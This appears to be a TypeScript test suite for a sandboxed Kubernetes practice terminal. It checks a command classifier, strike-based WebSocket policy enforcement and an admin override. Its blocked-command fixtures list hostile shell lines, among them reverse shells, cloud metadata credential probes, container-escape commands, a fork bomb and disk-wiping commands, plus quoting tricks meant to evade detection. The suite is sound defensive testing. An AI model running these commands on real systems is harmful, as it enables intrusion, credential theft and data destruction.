    const swept = await sweepOrphanedTerminalSandboxes(sweepRunner);
    assert.deepEqual(swept.containersRemoved, ['ctr-orphan-1', 'ctr-orphan-2']);
    assert.deepEqual(swept.networksRemoved, ['net-orphan-1']);
    const sweepDiscIdx = sweepOps.findIndex((a) => a[0] === 'network' && a[1] === 'disconnect' && a[2] === '-f');
    const sweepRmIdx = sweepOps.findIndex((a) => a[0] === 'network' && a[1] === 'rm' && a[2] === 'net-orphan-1');
    assert.ok(sweepDiscIdx >= 0 && sweepRmIdx > sweepDiscIdx);

    const preservedOps: string[][] = [];
    const preservedRunner: CommandRunner = {
      async run(_cmd, args): Promise<CommandResult> {
        preservedOps.push([...args]);
        if (args[0] === 'ps') return { code: 0, stdout: 'keep\nremove\n', stderr: '' };
        if (args[0] === 'inspect' && args[1] === '--format' && args[2]?.includes('.Config.Labels')) {
          return { code: 0, stdout: args.at(-1) === 'keep' ? 'keep-session\n' : 'other-session\n', stderr: '' };
        }
        if (args[0] === 'network' && args[1] === 'ls') return { code: 0, stdout: '', stderr: '' };
        return { code: 0, stdout: '', stderr: '' };
      },
    };
    const preserved = await sweepOrphanedTerminalSandboxes(preservedRunner, new Set(['keep-session']));
    assert.deepEqual(preserved.containersRemoved, ['remove']);
    assert.ok(!preservedOps.some((args) => args[0] === 'rm' && args.includes('keep')));
  } finally {
    rmSync(workDir, { recursive: true, force: true });
    runtimeFixture.cleanup();
  }
});

// ---------------------------------------------------------------------------
// 4. Layer 2: Command Classifier, Evasion Vectors, Zero False Positives & Sanitizer
// ---------------------------------------------------------------------------

test('Layer 2: classifyTerminalCommand blocks all 4 categories + evasion vectors, warns workstation node tools, and has zero false positives on CKA commands', () => {
  const blockedCases: Array<[string, string]> = [
    // HOST_POWER_CONTROL
    ['reboot', 'HOST_POWER_CONTROL'],
    ['/sbin/reboot', 'HOST_POWER_CONTROL'],
    ['shutdown -h now', 'HOST_POWER_CONTROL'],
    ['poweroff', 'HOST_POWER_CONTROL'],
    ['halt', 'HOST_POWER_CONTROL'],
    ['telinit 6', 'HOST_POWER_CONTROL'],
    ['init 0', 'HOST_POWER_CONTROL'],
    ['systemctl reboot', 'HOST_POWER_CONTROL'],
    ['systemctl poweroff', 'HOST_POWER_CONTROL'],
    ['sudo /sbin/shutdown -r now', 'HOST_POWER_CONTROL'],
    // CONTAINER_OR_HOST_ESCAPE
    ['docker ps', 'CONTAINER_OR_HOST_ESCAPE'],
    ['\\docker ps', 'CONTAINER_OR_HOST_ESCAPE'],
    ['"doc"ker images', 'CONTAINER_OR_HOST_ESCAPE'],
    ["'doc'ker exec -it cka-control-plane bash", 'CONTAINER_OR_HOST_ESCAPE'],
    ['sudo docker ps', 'CONTAINER_OR_HOST_ESCAPE'],
    ['env FOO=1 command /usr/bin/docker ps', 'CONTAINER_OR_HOST_ESCAPE'],
    ['bash -c "docker ps"', 'CONTAINER_OR_HOST_ESCAPE'],
    ['sh -lc "kind get clusters"', 'CONTAINER_OR_HOST_ESCAPE'],
    ['echo ok; podman ps', 'CONTAINER_OR_HOST_ESCAPE'],
    ['true && nsenter -t 1 -m', 'CONTAINER_OR_HOST_ESCAPE'],
    ['echo $(unshare -r)', 'CONTAINER_OR_HOST_ESCAPE'],
    ['ls | mount /dev/sda1 /mnt', 'CONTAINER_OR_HOST_ESCAPE'],
    ['chroot /host', 'CONTAINER_OR_HOST_ESCAPE'],
    ['sysctl -w kernel.hostname=evil', 'CONTAINER_OR_HOST_ESCAPE'],
    // NETWORK_OR_IMDS_ABUSE
    ['curl http://169.254.169.254/latest/meta-data/', 'NETWORK_OR_IMDS_ABUSE'],
    ['curl http://0xa9fea9fe/latest/meta-data/', 'NETWORK_OR_IMDS_ABUSE'],
    ['curl http://2852039166/latest/meta-data/', 'NETWORK_OR_IMDS_ABUSE'],
    ['curl http://[fd00:ec2::254]/latest/meta-data/', 'NETWORK_OR_IMDS_ABUSE'],
    ['curl http://metadata.google.internal/computeMetadata/v1/', 'NETWORK_OR_IMDS_ABUSE'],
    ['iptables -L', 'NETWORK_OR_IMDS_ABUSE'],
    ['nmap -sS 10.0.0.1', 'NETWORK_OR_IMDS_ABUSE'],
    ['bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', 'NETWORK_OR_IMDS_ABUSE'],
    ['nc -e /bin/sh 1.2.3.4 4444', 'NETWORK_OR_IMDS_ABUSE'],
    ['socat exec:/bin/sh tcp:1.2.3.4:4444', 'NETWORK_OR_IMDS_ABUSE'],
    // DESTRUCTIVE_OR_RESOURCE_BOMB
    [':(){ :|:& };:', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['kill -9 -1', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['kill -SIGKILL -1', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['kill -s 9 -1', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['killall bash', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['pkill -9 node', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['rm -rf /', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['rm -rf /*', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['rm --no-preserve-root -rf /tmp/x', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['mkfs.ext4 /dev/sda1', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['fdisk /dev/sda', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['dd if=/dev/zero of=/dev/sda bs=1M count=1', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['dd if=/dev/zero of=/tmp/huge bs=1M count=65', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['fallocate -l 128M /tmp/big', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ['truncate -s 100M /tmp/big', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
  ];

  for (const [cmd, expectedCode] of blockedCases) {
    const decision = classifyTerminalCommand(cmd, { context: 'workstation' });
    assert.equal(decision.action, 'blocked', `Expected blocked for: ${cmd}`);
    assert.equal(decision.code, expectedCode, `Wrong code for: ${cmd}`);
  }

  // Workstation warning vs Node allow
  for (const nodeTool of [
    'systemctl status kubelet',
    'journalctl -u kubelet -n 20',
    'crictl ps',
    'kubeadm token list',
  ]) {
    const wsDec = classifyTerminalCommand(nodeTool, { context: 'workstation' });
    assert.equal(wsDec.action, 'warning', `Expected warning on workstation for: ${nodeTool}`);
    assert.equal(wsDec.code, 'NODE_TOOL_ON_WORKSTATION');

    const nodeDec = classifyTerminalCommand(nodeTool, { context: 'node' });
    assert.equal(nodeDec.action, 'allow', `Expected allow on node for: ${nodeTool}`);
  }

  // Zero false positives on legitimate CKA commands
  const allowedCommands = [
    'kubectl get pods -A',
    'k apply -f deployment.yaml',
    'helm list -A',
    'openssl x509 -in /etc/kubernetes/pki/apiserver.crt -noout -text',
    "jq '.items[].metadata.name' pods.json",
    'etcdctl snapshot save /tmp/etcd-backup.db',
    'curl -k https://localhost:6443/livez',
    'vim /workspace/pod.yaml',
    'cat /workspace/pod.yaml | grep image | awk \'{print $2}\' | sed \'s/"//g\'',
    'tar -czf /tmp/backup.tar.gz /workspace && base64 /tmp/backup.tar.gz',
    'kill -15 4242',
    'rm -rf /workspace/test',
    'dd if=/dev/zero of=/tmp/test bs=1M count=4',
    'fallocate -l 16M /tmp/file',
    'truncate -s 8M /tmp/file',
    'sysctl net.ipv4.ip_forward',
    'ssh control-plane "systemctl status kubelet"',
    'ssh worker "crictl ps"',
  ];
  for (const cmd of allowedCommands) {
    const decision = classifyTerminalCommand(cmd, { context: 'workstation' });
    assert.equal(decision.action, 'allow', `False positive on legitimate CKA command: ${cmd}`);
  }

  // Admin override bypasses Layer 2 classifier
  assert.equal(
    classifyTerminalCommand('reboot', { context: 'workstation', adminOverrideActive: true }).action,
    'allow',
  );

  // sanitizeCommandPreview strips ANSI, redacts secrets, collapses whitespace, caps <= 80 chars
  const secretVal = `tok_${randomBytes(10).toString('hex')}`;
  const preview = sanitizeCommandPreview(
    `\x1b[31mcurl\x1b[0m -H "Authorization: Bearer super_secret_jwt_12345"\n\thttp://example.com/${secretVal} ${'a'.repeat(120)}`,
    [secretVal],
  );
  assert.ok(preview.length <= TERMINAL_COMMAND_PREVIEW_MAX_LEN);
  assert.equal(preview.includes('\x1b'), false);
  assert.equal(preview.includes('\n'), false);
  assert.equal(preview.includes('super_secret_jwt_12345'), false);
  assert.equal(preview.includes(secretVal), false);
  assert.match(preview, /\[REDACTED\]/);
});

// ---------------------------------------------------------------------------
// 5. Layer 2: Non-Spoofable WS Framing, TSB-EDGE-03/04 Anti-Forgery, Strikes,
//    1008 POLICY_VIOLATION, Force-Reap on Pause/Delete/1008 & Prometheus Metrics
// ---------------------------------------------------------------------------

test('Layer 2 + TSB-EDGE-03/04: non-spoofable WS framing, anti-forgery, 5/5 strikes -> 1008 POLICY_VIOLATION + force-reap + reconnect + Prometheus metrics (0 SQL)', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-ws-policy-'));
  const store = openStore(join(dir, 'local.db'));
  const hostKc = join(dir, 'cka-pol1.kubeconfig');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

  const dockerCalls: string[][] = [];
  const createdNets = new Set<string>();
  const fakeDockerRunner: CommandRunner = {
    async run(_cmd, args): Promise<CommandResult> {
      dockerCalls.push([...args]);
      if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
        return { code: 0, stdout: 'kindest/node:v1.35.1\n', stderr: '' };
      }
      if (args[0] === 'inspect' && args[2] === '{{.State.Running}}') {
        return { code: 0, stdout: 'true\n', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'inspect') {
        const net = args[args.length - 1]!;
        return createdNets.has(net) ? { code: 0, stdout: 'id\n', stderr: '' } : { code: 1, stdout: '', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'create') {
        createdNets.add(args[args.length - 1]!);
        return { code: 0, stdout: 'id\n', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const sessionId = 'sess-policy-ws-1';
  let liveStatus: 'running' | 'paused' = 'running';
  const liveSession = {
    id: sessionId,
    get status() {
      return liveStatus;
    },
    set status(v: 'running' | 'paused') {
      liveStatus = v;
    },
    cluster: { name: 'cka-pol1', context: 'kind-cka-pol1', kubeconfig: hostKc },
    createdAt: '2026-12-18T10:00:00.000Z',
  };

  const auditLogs: Record<string, unknown>[] = [];
  const ptyCtrls: ReturnType<typeof makeFakePty>[] = [];

  const app = buildServer({
    content: loadContent(),
    store,
    sessions: {
      get: (id: string) => (id === sessionId ? liveSession : undefined),
      list: () => [liveSession],
      attachSocket: () => () => {},
      pause: async (id: string) => {
        if (id !== sessionId) return null;
        liveStatus = 'paused';
        return liveSession;
      },
      resume: async (id: string) => {
        if (id !== sessionId) return null;
        liveStatus = 'running';
        return liveSession;
      },
      destroy: async (id: string) => id === sessionId,
      now: () => new Date('2026-12-18T10:00:00.000Z'),
    } as never,
    createPty: async () => {
      const ctrl = makeFakePty({ initialPrompt: 'learner@cka:~$ ' });
      ptyCtrls.push(ctrl);
      return ctrl.pty;
    },
    terminalSandboxRunner: fakeDockerRunner,
    terminalEnv: { CKA_TERMINAL_SANDBOX_MODE: 'container' },
    metricsEnv: { CKA_METRICS_ENABLED: 'true' },
    terminalPolicyAuditLog: (entry) => auditLogs.push(entry),
  });

  await app.listen({ port: 0, host: '127.0.0.1' });
  const addr = app.server.address();
  assert.ok(addr && typeof addr !== 'string');
  const wsUrl = `ws://127.0.0.1:${addr.port}/ws/terminal?session=${sessionId}`;

  const connectAndCollect = () => {
    const ws = new WebSocket(wsUrl);
    const frames: ServerTerminalFrame[] = [];
    let closeInfo: { code: number; reason: string } | null = null;
    ws.on('message', (raw) => {
      frames.push(JSON.parse(raw.toString()) as ServerTerminalFrame);
    });
    ws.on('close', (code, reason) => {
      closeInfo = { code, reason: reason.toString() };
    });
    return {
      ws,
      frames,
      getClose: () => closeInfo,
    };
  };

  try {
    // 1. Connect: receives { type: "output", data } and { type: "admin_override", active: false, available: false, expiresAt: null }
    const c1 = connectAndCollect();
    await waitFor(
      () =>
        c1.frames.some((f) => f.type === 'output' && f.data.includes('learner@cka:~$ ')) &&
        c1.frames.some((f) => f.type === 'admin_override'),
    );
    const initOverride = c1.frames.find((f) => f.type === 'admin_override');
    assert.deepEqual(initOverride, {
      type: 'admin_override',
      active: false,
      available: false,
      expiresAt: null,
    });

    // 2. TSB-EDGE-03 / TSB-EDGE-04: echoing a spoofed policy_notice JSON OR magic string
    //    NEVER emits a control frame or increments strikes!
    const spoofedJson = JSON.stringify({
      type: 'policy_notice',
      severity: 'blocked',
      code: 'HOST_POWER_CONTROL',
      commandPreview: 'spoofed',
      message: 'fake',
      strikes: 5,
      maxStrikes: 5,
      timestamp: '2026-12-18T10:00:00.000Z',
    });
    c1.ws.send(JSON.stringify({ type: 'input', data: `echo '${spoofedJson}'\n` }));
    c1.ws.send(JSON.stringify({ type: 'input', data: 'echo __CKA_POLICY_BLOCK__:HOST_POWER_CONTROL\n' }));
    await waitFor(() => c1.frames.some((f) => f.type === 'output' && f.data.includes('__CKA_POLICY_BLOCK__')));
    assert.equal(
      c1.frames.filter((f) => f.type === 'policy_notice').length,
      0,
      'Echoing JSON control frames or magic strings must NEVER forge policy_notice',
    );

    // 3. Warning on workstation (`systemctl status kubelet`) emits warning notice with 0 strikes
    c1.ws.send(JSON.stringify({ type: 'input', data: 'systemctl status kubelet\n' }));
    await waitFor(() =>
      c1.frames.some((f) => f.type === 'policy_notice' && f.code === 'NODE_TOOL_ON_WORKSTATION'),
    );
    const warnFrame = c1.frames.find(
      (f) => f.type === 'policy_notice' && f.code === 'NODE_TOOL_ON_WORKSTATION',
    );
    assert.ok(warnFrame && warnFrame.type === 'policy_notice');
    assert.equal(warnFrame.severity, 'warning');
    assert.equal(warnFrame.strikes, 0);

    // 4. Strikes 1..2 on c1, then disconnect prematurely -> strikes MUST persist across reconnect!
    c1.ws.send(JSON.stringify({ type: 'input', data: 'reboot\n' }));
    c1.ws.send(JSON.stringify({ type: 'input', data: 'docker ps\n' }));
    await waitFor(
      () => c1.frames.filter((f) => f.type === 'policy_notice' && f.severity === 'blocked').length === 2,
    );
    const blockedOnC1 = c1.frames.filter(
      (f): f is Extract<ServerTerminalFrame, { type: 'policy_notice' }> =>
        f.type === 'policy_notice' && f.severity === 'blocked',
    );
    assert.equal(blockedOnC1[0]!.strikes, 1);
    assert.equal(blockedOnC1[1]!.strikes, 2);
    // Neither blocked command was executed (`reboot\n` / `docker ps\n` never reached PTY; only `\x03`)
    assert.equal(ptyCtrls[0]!.writes.some((w) => w.includes('reboot') || w.includes('docker ps')), false);

    c1.ws.close();
    await waitFor(() => c1.getClose() !== null);

    // 5. Reconnect (c2): strikes resume at 3, 4, 5 -> 5/5 closes WS with 1008 POLICY_VIOLATION
    //    and force-reaps container while keeping lab session alive!
    const c2 = connectAndCollect();
    await waitFor(() => c2.frames.some((f) => f.type === 'admin_override'));

    const dockerRmBefore5 = dockerCalls.filter(
      (a) => a[0] === 'rm' && a[1] === '-f' && a[2] === sandboxContainerNameFor(sessionId),
    ).length;

    c2.ws.send(JSON.stringify({ type: 'input', data: 'curl http://169.254.169.254/\n' }));
    c2.ws.send(JSON.stringify({ type: 'input', data: 'rm -rf /\n' }));
    c2.ws.send(JSON.stringify({ type: 'input', data: 'shutdown -h now\n' }));

    await waitFor(() => c2.getClose() !== null);
    assert.deepEqual(c2.getClose(), { code: 1008, reason: 'POLICY_VIOLATION' });

    const blockedOnC2 = c2.frames.filter(
      (f): f is Extract<ServerTerminalFrame, { type: 'policy_notice' }> =>
        f.type === 'policy_notice' && f.severity === 'blocked',
    );
    assert.deepEqual(
      blockedOnC2.map((f) => f.strikes),
      [3, 4, TERMINAL_POLICY_MAX_STRIKES],
    );
    assert.equal(liveSession.status, 'running', '1008 POLICY_VIOLATION must keep lab session alive');

    await waitFor(
      () =>
        dockerCalls.filter(
          (a) => a[0] === 'rm' && a[1] === '-f' && a[2] === sandboxContainerNameFor(sessionId),
        ).length > dockerRmBefore5,
    );

    // 6. Reconnect after 1008 works cleanly and strikes were reset to 0!
    const c3 = connectAndCollect();
    await waitFor(() => c3.frames.some((f) => f.type === 'admin_override'));
    c3.ws.send(JSON.stringify({ type: 'input', data: 'reboot\n' }));
    await waitFor(() => c3.frames.some((f) => f.type === 'policy_notice' && f.severity === 'blocked'));
    const freshStrike = c3.frames.find((f) => f.type === 'policy_notice' && f.severity === 'blocked');
    assert.ok(freshStrike && freshStrike.type === 'policy_notice');
    assert.equal(freshStrike.strikes, 1);

    // 7. Session pause force-reaps container (`TSB-EDGE-04`)
    const rmBeforePause = dockerCalls.filter(
      (a) => a[0] === 'rm' && a[1] === '-f' && a[2] === sandboxContainerNameFor(sessionId),
    ).length;
    const pauseRes = await app.inject({ method: 'POST', url: `/api/sessions/${sessionId}/pause` });
    assert.equal(pauseRes.statusCode, 200);
    assert.ok(
      dockerCalls.filter(
        (a) => a[0] === 'rm' && a[1] === '-f' && a[2] === sandboxContainerNameFor(sessionId),
      ).length > rmBeforePause,
      'Session pause must force-reap sandbox container',
    );
    c3.ws.close();

    // 8. Prometheus metrics on GET /api/metrics expose cka_terminal_policy_events_total{environment,severity,code}
    const metricsRes = await app.inject({ method: 'GET', url: '/api/metrics' });
    assert.equal(metricsRes.statusCode, 200);
    assert.match(
      metricsRes.body,
      /cka_terminal_policy_events_total\{environment="local",severity="warning",code="NODE_TOOL_ON_WORKSTATION"\} 1/,
    );
    assert.match(
      metricsRes.body,
      /cka_terminal_policy_events_total\{environment="local",severity="blocked",code="HOST_POWER_CONTROL"\} 3/,
    );
    assert.match(
      metricsRes.body,
      /cka_terminal_policy_events_total\{environment="local",severity="blocked",code="CONTAINER_OR_HOST_ESCAPE"\} 1/,
    );
    assert.match(
      metricsRes.body,
      /cka_terminal_policy_events_total\{environment="local",severity="blocked",code="NETWORK_OR_IMDS_ABUSE"\} 1/,
    );
    assert.match(
      metricsRes.body,
      /cka_terminal_policy_events_total\{environment="local",severity="blocked",code="DESTRUCTIVE_OR_RESOURCE_BOMB"\} 1/,
    );

    // Structured audit logs emitted for policy events with unredacted policyCode (SRE P1-2)
    assert.ok(auditLogs.some((e) => e.event === 'terminal_policy_event' && e.policyCode === 'HOST_POWER_CONTROL'));
    assert.equal(auditLogs.some((e) => e.code === '[REDACTED]'), false);

    // 9. Session delete runs disconnect -f before network rm
    const delLenBefore = dockerCalls.length;
    const delRes = await app.inject({ method: 'DELETE', url: `/api/sessions/${sessionId}` });
    assert.equal(delRes.statusCode, 200);
    const delOps = dockerCalls.slice(delLenBefore);
    const dIdx = delOps.findIndex((a) => a[0] === 'network' && a[1] === 'disconnect' && a[2] === '-f');
    const rIdx = delOps.findIndex((a) => a[0] === 'network' && a[1] === 'rm');
    assert.ok(dIdx >= 0 && rIdx > dIdx);
  } finally {
    await app.close();
    store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('Layer 2: previewMockRunner enforces JSON framing, policy blocking, 1008 POLICY_VIOLATION, and Prometheus metrics with 0 Neon SQL on /api/metrics', async () => {
  const pool = new TopologyFakeNeonPgPool('cka_preview');
  const metricsToken = `mtr_${randomBytes(24).toString('hex')}`;
  const srv = createMainServer({
    env: {
      ...buildBoundaryEnv('preview'),
      CKA_METRICS_ENABLED: 'true',
      CKA_PREVIEW_METRICS_BEARER_TOKEN: metricsToken,
    },
    runner: {
      async run(cmd, args) {
        throw new Error(`Preview mock runner must never shell out: ${cmd} ${args.join(' ')}`);
      },
    },
    neonPoolFactory: () => pool,
    webDistDir: null,
    logger: false,
  });

  await srv.app.listen({ port: 0, host: '127.0.0.1' });
  const addr = srv.app.server.address();
  assert.ok(addr && typeof addr !== 'string');

  try {
    const owner = seedAccountSession(srv.store, {
      providerSub: 'sub-preview-pol',
      email: 'owner@example.com',
      name: 'Owner',
      rawToken: `tok-prev-${randomBytes(8).toString('hex')}`,
    });
    await srv.neonStoreSync!.flush();

    const createRes = await srv.app.inject({
      method: 'POST',
      url: '/api/sessions',
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { exerciseNumber: 1 },
    });
    assert.equal(createRes.statusCode, 201);
    const sessionId = (createRes.json() as { id: string }).id;

    const ticketRes = await srv.app.inject({
      method: 'POST',
      url: `/api/sessions/${sessionId}/terminal-ticket`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
    });
    assert.equal(ticketRes.statusCode, 201);
    const ticket = (ticketRes.json() as { ticket: string }).ticket;

    const ws = new WebSocket(`ws://127.0.0.1:${addr.port}/ws/terminal?session=${sessionId}`, {
      headers: { origin: PREVIEW_ORIGIN, cookie: owner.cookie },
    });
    const frames: ServerTerminalFrame[] = [];
    let closedCode: number | null = null;
    let closedReason = '';
    ws.on('open', () => ws.send(JSON.stringify({ type: 'ticket', ticket })));
    ws.on('message', (raw) => frames.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    ws.on('close', (code, reason) => {
      closedCode = code;
      closedReason = reason.toString();
    });

    await waitFor(
      () =>
        frames.some((f) => f.type === 'output' && f.data.includes('preview@cka:~$ ')) &&
        frames.some((f) => f.type === 'admin_override'),
    );

    // Trigger 5 blocked commands in preview mock terminal -> 1008 POLICY_VIOLATION
    for (const cmd of ['reboot', 'docker ps', 'iptables -L', 'rm -rf /', 'poweroff']) {
      ws.send(JSON.stringify({ type: 'input', data: `${cmd}\r` }));
    }
    await waitFor(() => closedCode !== null);
    assert.equal(closedCode, 1008);
    assert.equal(closedReason, 'POLICY_VIOLATION');

    // Scrape GET /api/metrics -> 0 additional SQL queries!
    const queriesBefore = pool.queries.length;
    const metricsRes = await srv.app.inject({
      method: 'GET',
      url: '/api/metrics',
      headers: { authorization: `Bearer ${metricsToken}` },
    });
    assert.equal(metricsRes.statusCode, 200);
    assert.equal(pool.queries.length, queriesBefore, 'GET /api/metrics must execute 0 SQL queries');
    assert.match(
      metricsRes.body,
      /cka_terminal_policy_events_total\{environment="preview",severity="blocked",code="HOST_POWER_CONTROL"\} 2/,
    );
    assert.match(
      metricsRes.body,
      /cka_terminal_policy_events_total\{environment="preview",severity="blocked",code="CONTAINER_OR_HOST_ESCAPE"\} 1/,
    );
  } finally {
    await srv.app.close();
  }
});

// ---------------------------------------------------------------------------
// 6. Layer 3: CWE-798 & TSB-EDGE-05 Fail-Closed Break-Glass Admin Override
// ---------------------------------------------------------------------------

test('Layer 3 (CWE-798 & TSB-EDGE-05): startup validation rejects malformed hashes & lockscreen hash reuse, and registers admin hash in Loki extraSecrets', async () => {
  // Unset -> disabled (available: false)
  assert.equal(resolveTerminalAdminConfig({}).configured, false);

  // Malformed or non-scrypt hash -> fail-closed startup throw
  assert.throws(
    () => resolveTerminalAdminConfig({ CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: 'plain-text-not-scrypt' }),
    /CKA_TERMINAL_ADMIN_PASSPHRASE_HASH is invalid/,
  );
  assert.throws(
    () => resolveTerminalAdminConfig({ CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: '$2b$10$invalidbcrypt' }),
    /CKA_TERMINAL_ADMIN_PASSPHRASE_HASH is invalid/,
  );

  // TSB-EDGE-05: identical hash to CKA_LOCKSCREEN_PASSPHRASE_HASH MUST fail startup closed!
  const sharedPass = generateEphemeralPassphrase();
  const sharedHash = await hashPassphrase(sharedPass);
  assert.throws(
    () =>
      resolveTerminalAdminConfig({
        CKA_LOCKSCREEN_PASSPHRASE_HASH: sharedHash,
        CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: sharedHash,
        CKA_ADMIN_EMAILS: 'admin@example.com',
      }),
    /must be distinct from CKA_LOCKSCREEN_PASSPHRASE_HASH/,
  );

  // Distinct hash without CKA_ADMIN_EMAILS stays disabled (`configured: false`)
  const adminPass = generateEphemeralPassphrase();
  const adminHash = await hashPassphrase(adminPass);
  assert.equal(
    resolveTerminalAdminConfig({
      CKA_LOCKSCREEN_PASSPHRASE_HASH: sharedHash,
      CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: adminHash,
    }).configured,
    false,
  );

  // Distinct hash + CKA_ADMIN_EMAILS -> configured
  const validCfg = resolveTerminalAdminConfig({
    CKA_LOCKSCREEN_PASSPHRASE_HASH: sharedHash,
    CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: adminHash,
    CKA_ADMIN_EMAILS: ' Admin@Example.com , ops@example.com ',
  });
  assert.equal(validCfg.configured, true);
  assert.equal(validCfg.adminEmails.has('admin@example.com'), true);
  assert.equal(validCfg.adminEmails.has('ops@example.com'), true);

  // createMainServer fails closed on malformed or reused admin passphrase hash
  assert.throws(
    () =>
      createMainServer({
        env: {
          CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: 'not-scrypt',
          CKA_ADMIN_EMAILS: 'admin@example.com',
        },
        logger: false,
      }),
    /CKA_TERMINAL_ADMIN_PASSPHRASE_HASH/,
  );
  assert.throws(
    () =>
      createMainServer({
        env: {
          CKA_LOCKSCREEN_PASSPHRASE_HASH: sharedHash,
          CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: sharedHash,
          CKA_ADMIN_EMAILS: 'admin@example.com',
        },
        logger: false,
      }),
    /must be distinct from CKA_LOCKSCREEN_PASSPHRASE_HASH/,
  );

  // Observability Loki shipper registers CKA_TERMINAL_ADMIN_PASSPHRASE_HASH in extraSecrets
  const lokiCfg = resolveLokiShipperConfig(
    {
      CKA_LOKI_HTTP_SHIPPER_ENABLED: 'true',
      GRAFANA_LOKI_URL: 'https://logs-prod.grafana.net',
      GRAFANA_LOKI_USER: '12345',
      GRAFANA_API_KEY: `glc_${randomBytes(16).toString('hex')}`,
      CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: adminHash,
    },
    'preview',
  );
  assert.equal(lokiCfg.enabled, true);
  assert.ok(lokiCfg.extraSecrets.includes(adminHash));
});

test('Layer 3 (CWE-798 & TSB-EDGE-05): full HTTP + WS admin override lifecycle (disabled, CSRF, RBAC, 401 2->1, 429 900s + 1008 ADMIN_UNLOCK_LOCKOUT + cross-session lockout, unlock broadcast, Layer-2-only bypass, auto-expiry, and manual lock)', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-admin-override-'));
  const store = openStore(join(dir, 'local.db'));

  const adminPassphrase = generateEphemeralPassphrase();
  const adminHash = await hashPassphrase(adminPassphrase);
  const origin = 'http://localhost:5173';

  const adminUser = seedAccountSession(store, {
    providerSub: 'sub-admin-1',
    email: 'admin@example.com',
    name: 'Admin',
    rawToken: `tok-admin-${randomBytes(8).toString('hex')}`,
  });
  store.updateAuthAccountModeration(adminUser.accountId, 'admin', false);
  const learnerUser = seedAccountSession(store, {
    providerSub: 'sub-learner-1',
    email: 'learner@example.com',
    name: 'Learner',
    rawToken: `tok-learner-${randomBytes(8).toString('hex')}`,
  });

  const sessA = 'sess-admin-a';
  const sessB = 'sess-admin-b';
  const sessLearner = 'sess-learner-c';

  for (const [sid, acctId, cluster] of [
    [sessA, adminUser.accountId, 'cka-adma'],
    [sessB, adminUser.accountId, 'cka-admb'],
    [sessLearner, learnerUser.accountId, 'cka-lrnc'],
  ] as const) {
    store.createSession({
      id: sid,
      accountId: acctId,
      kind: 'exercise',
      examId: null,
      exerciseNumber: 1,
      status: 'running',
      clusterName: cluster,
      createdAt: '2026-12-18T10:00:00.000Z',
    });
  }

  const liveSessions = new Map([
    [
      sessA,
      {
        id: sessA,
        status: 'running' as const,
        cluster: { name: 'cka-adma', context: 'kind-cka-adma', kubeconfig: '/tmp/fake-a' },
        createdAt: '2026-12-18T10:00:00.000Z',
      },
    ],
    [
      sessB,
      {
        id: sessB,
        status: 'running' as const,
        cluster: { name: 'cka-admb', context: 'kind-cka-admb', kubeconfig: '/tmp/fake-b' },
        createdAt: '2026-12-18T10:00:00.000Z',
      },
    ],
    [
      sessLearner,
      {
        id: sessLearner,
        status: 'running' as const,
        cluster: { name: 'cka-lrnc', context: 'kind-cka-lrnc', kubeconfig: '/tmp/fake-c' },
        createdAt: '2026-12-18T10:00:00.000Z',
      },
    ],
  ]);

  // 1. Disabled-by-default server returns 403 ADMIN_OVERRIDE_DISABLED with Cache-Control: no-store
  const disabledApp = buildServer({
    content: loadContent(),
    store,
    sessions: {
      get: (id: string) => liveSessions.get(id),
      list: () => [...liveSessions.values()],
      attachSocket: () => () => {},
      now: () => new Date('2026-12-18T10:00:00.000Z'),
    } as never,
    createPty: async () => makeFakePty({ initialPrompt: '$ ' }).pty,
    terminalEnv: { CKA_ADMIN_EMAILS: 'admin@example.com' },
  });
  try {
    const disReview = await disabledApp.inject({
      method: 'POST',
      url: '/api/admin/terminal-overrides',
      headers: { origin, cookie: adminUser.cookie },
      payload: { sessionId: sessA, command: 'kubectl get pods', blockReason: 'policy', adminReason: 'disabled-config regression' },
    });
    assert.equal(disReview.statusCode, 201);
    const disId = (disReview.json() as { id: string }).id;
    const disRes = await disabledApp.inject({
      method: 'POST',
      url: `/api/admin/terminal-overrides/${disId}/confirm`,
      headers: { origin, cookie: adminUser.cookie },
      payload: { command: 'kubectl get pods' },
    });
    assert.equal(disRes.statusCode, 403);
    assert.equal((disRes.json() as { error: string }).error, 'ADMIN_OVERRIDE_DISABLED');
  } finally {
    await disabledApp.close();
  }

  // 2. Enabled server with controllable clock & short TTL (120ms) for auto-expiry verification
  let nowMs = Date.parse('2026-12-18T10:00:00.000Z');
  const ptyCtrls: ReturnType<typeof makeFakePty>[] = [];
  const app = buildServer({
    content: loadContent(),
    store,
    sessions: {
